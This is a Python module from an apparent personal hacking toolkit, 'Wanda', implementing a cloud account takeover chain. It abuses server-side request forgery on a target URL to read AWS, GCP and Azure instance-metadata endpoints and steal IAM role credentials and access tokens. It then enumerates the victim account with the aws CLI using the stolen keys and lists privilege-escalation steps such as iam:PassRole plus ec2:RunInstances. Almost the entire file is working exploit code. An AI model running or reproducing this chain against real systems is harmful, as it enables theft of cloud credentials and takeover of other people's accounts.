# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/infra_cloud_takeover.py — NEW FILE. Cloud account takeover chains.
import urllib.request
import urllib.error
import urllib.parse
import json
import re
import subprocess
import os
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "infra_cloud_takeover",
    "category": "exploit",
    "description": "Cloud takeover — IMDS → STS → IAM → S3/EC2 privesc chain",
    "short_desc": "Cloud takeover chain",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "ENV": "aws",           # aws | gcp | azure
    "CREDENTIALS": "",      # AKIA...:secret for AWS
    "SESSION_TOKEN": "",
    "REGION": "us-east-1",
}
REQUIRED = ["TARGET"]

# AWS IMDS — SSRF chain to credentials
AWS_IMDS_CHAIN = {
    "token_url": "http://169.254.169.254/latest/api/token",
    "token_ttl": "21600",
    "creds_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "user_data_url": "http://169.254.169.254/latest/user-data",
    "instance_id_url": "http://169.254.169.254/latest/meta-data/instance-id",
    "account_id_url": "http://169.254.169.254/latest/meta-data/identity-credentials/ec2/info",
}

# IAM permissions that are dangerous
DANGEROUS_IAM = {
    "s3:*": "full S3 access",
    "s3:GetObject": "read S3 objects",
    "s3:PutObject": "write S3 objects",
    "ec2:*": "full EC2 access",
    "ec2:RunInstances": "launch new EC2 instances",
    "iam:CreateAccessKey": "create new AWS keys",
    "iam:CreateUser": "create IAM users",
    "iam:AttachUserPolicy": "attach admin policies",
    "iam:PassRole": "escalate privilege",
    "sts:AssumeRole": "assume other roles",
    "lambda:CreateFunction": "deploy lambda for privesc",
    "lambda:InvokeFunction": "invoke lambda for privesc",
    "ssm:SendCommand": "run commands on EC2",
}


def _extract_aws_creds(client, ssrf_url, param, findings):
    """Try to extract AWS creds via SSRF."""
    # Step 1: Get IMDSv2 token (requires PUT — usually fails via SSRF unless fetch is flexible)
    # Step 2: Get role name
    parsed = urllib.parse.urlparse(ssrf_url)
    base = urllib.parse.urlunparse(parsed._replace(query=""))
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}

    info("attempting to enumerate IAM role...")
    qs[param] = AWS_IMDS_CHAIN["creds_url"]
    test_url = base + "?" + urllib.parse.urlencode(qs)
    r = client.get(test_url, timeout=15)
    if not r.ok:
        return None

    role_name = (r.body or "").strip().split("\n")[0][:100]
    if not role_name or "error" in role_name.lower():
        return None
    found(f"discovered role name: {role_name}")

    # Step 3: Get credentials for role
    info(f"fetching creds for role {role_name}...")
    creds_url = AWS_IMDS_CHAIN["creds_url"] + role_name
    qs[param] = creds_url
    test_url = base + "?" + urllib.parse.urlencode(qs)
    r2 = client.get(test_url, timeout=15)
    if not r2.ok:
        return None

    body = r2.body or ""
    # parse AccessKeyId, SecretAccessKey, Token
    try:
        # might be in JSON or in key:value format
        if body.strip().startswith("{"):
            creds = json.loads(body)
        else:
            creds = {}
            for line in body.splitlines():
                if ":" in line:
                    k, v = line.split(":", 1)
                    creds[k.strip()] = v.strip()
    except Exception:
        return None

    return {
        "role": role_name,
        "access_key": creds.get("AccessKeyId", ""),
        "secret_key": creds.get("SecretAccessKey", ""),
        "session_token": creds.get("Token", ""),
        "expiration": creds.get("Expiration", ""),
    }


def _try_aws_cli(creds, findings):
    """Use aws CLI to enumerate with extracted creds."""
    if not creds.get("access_key"):
        return None
    try:
        env = os.environ.copy()
        env["AWS_ACCESS_KEY_ID"] = creds["access_key"]
        env["AWS_SECRET_ACCESS_KEY"] = creds["secret_key"]
        if creds.get("session_token"):
            env["AWS_SESSION_TOKEN"] = creds["session_token"]

        info("running aws CLI enumeration...")
        for cmd in [
            ["aws", "sts", "get-caller-identity"],
            ["aws", "iam", "get-user"],
            ["aws", "iam", "list-attached-user-policies", "--user-name", creds.get("user", "")],
            ["aws", "s3", "ls"],
        ]:
            try:
                result = subprocess.run(cmd, env=env, capture_output=True, text=True, timeout=30)
                if result.returncode == 0:
                    info(f"  {cmd[-2] if len(cmd) > 1 else cmd[0]}:")
                    info(f"    {result.stdout[:200]}")
            except FileNotFoundError:
                info("  aws CLI not installed")
                return None
            except Exception as e:
                info(f"  error: {e}")
    except Exception as e:
        info(f"error: {e}")


def run(options, findings=None):
    target = options["TARGET"].strip()
    env = options.get("ENV", "aws").lower()
    creds_opt = options.get("CREDENTIALS", "").strip()
    region = options.get("REGION", "us-east-1")

    client = get_client(findings.workspace if findings else "default")
    module("CLOUD TAKEOVER CHAIN")
    info(f"Target: {target}")
    info(f"Env: {env}")

    # 1. If creds provided directly — enumerate with them
    if creds_opt:
        if ":" not in creds_opt:
            err("CREDENTIALS must be access_key:secret")
            return
        ak, sk = creds_opt.split(":", 1)
        info("testing provided credentials...")
        creds = {"access_key": ak, "secret_key": sk, "session_token": ""}
        _try_aws_cli(creds, findings)
        divider()
        success("cloud takeover check complete")
        return

    # 2. IMDS via SSRF
    if env == "aws":
        divider()
        info("testing AWS IMDS v1 via SSRF...")
        # determine SSRF param
        parsed = urllib.parse.urlparse(target)
        params = list(urllib.parse.parse_qs(parsed.query).keys())
        if not params:
            info("no query params — provide ?url=<param> for SSRF")
            params = ["url"]

        for param in params[:3]:
            creds = _extract_aws_creds(client, target, param, findings)
            if creds:
                found(f"AWS CREDS EXTRACTED: {creds['role']}")
                warn(f"  access_key: {creds['access_key'][:20]}...")
                warn(f"  secret_key: {creds['secret_key'][:20]}...")
                if findings:
                    findings.add_cred(creds["access_key"], creds["secret_key"],
                                       target, service="aws_iam")
                    findings.add_vuln({
                        "type": "aws_iam_credentials_leaked",
                        "url": target,
                        "detail": f"role {creds['role']} — {creds['access_key'][:20]}...",
                    }, severity="CRITICAL")
                break

    # 3. GCP
    elif env == "gcp":
        divider()
        info("testing GCP metadata via SSRF...")
        gcp_url = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
        parsed = urllib.parse.urlparse(target)
        params = list(urllib.parse.parse_qs(parsed.query).keys()) or ["url"]
        for param in params[:3]:
            base = urllib.parse.urlunparse(parsed._replace(query=""))
            qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
            qs[param] = gcp_url
            test_url = base + "?" + urllib.parse.urlencode(qs)
            r = client.get(test_url, headers={"Metadata-Flavor": "Google"}, timeout=10)
            if r.ok and "access_token" in (r.body or ""):
                found("GCP ACCESS TOKEN LEAKED via SSRF")
                info(f"  {r.body[:200]}")
                if findings:
                    findings.add_vuln({
                        "type": "gcp_token_leaked",
                        "url": test_url,
                        "detail": "GCP access token via SSRF",
                    }, severity="CRITICAL")
                break

    # 4. Azure
    elif env == "azure":
        divider()
        info("testing Azure IMDS via SSRF...")
        azure_url = "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
        parsed = urllib.parse.urlparse(target)
        params = list(urllib.parse.parse_qs(parsed.query).keys()) or ["url"]
        for param in params[:3]:
            base = urllib.parse.urlunparse(parsed._replace(query=""))
            qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
            qs[param] = azure_url
            test_url = base + "?" + urllib.parse.urlencode(qs)
            r = client.get(test_url, headers={"Metadata": "true"}, timeout=10)
            if r.ok and "access_token" in (r.body or ""):
                found("AZURE ACCESS TOKEN LEAKED via SSRF")
                info(f"  {r.body[:200]}")
                if findings:
                    findings.add_vuln({
                        "type": "azure_token_leaked",
                        "url": test_url,
                        "detail": "Azure access token via SSRF",
                    }, severity="CRITICAL")
                break

    divider()
    success("cloud takeover chain complete")
    info("next steps:")
    info("  if AWS creds extracted:")
    info("    - aws sts get-caller-identity")
    info("    - aws iam list-attached-user-policies")
    info("    - aws s3 ls  (check all buckets)")
    info("    - aws ec2 describe-instances")
    info("  escalation: iam:PassRole + ec2:RunInstances → attach role to new EC2")
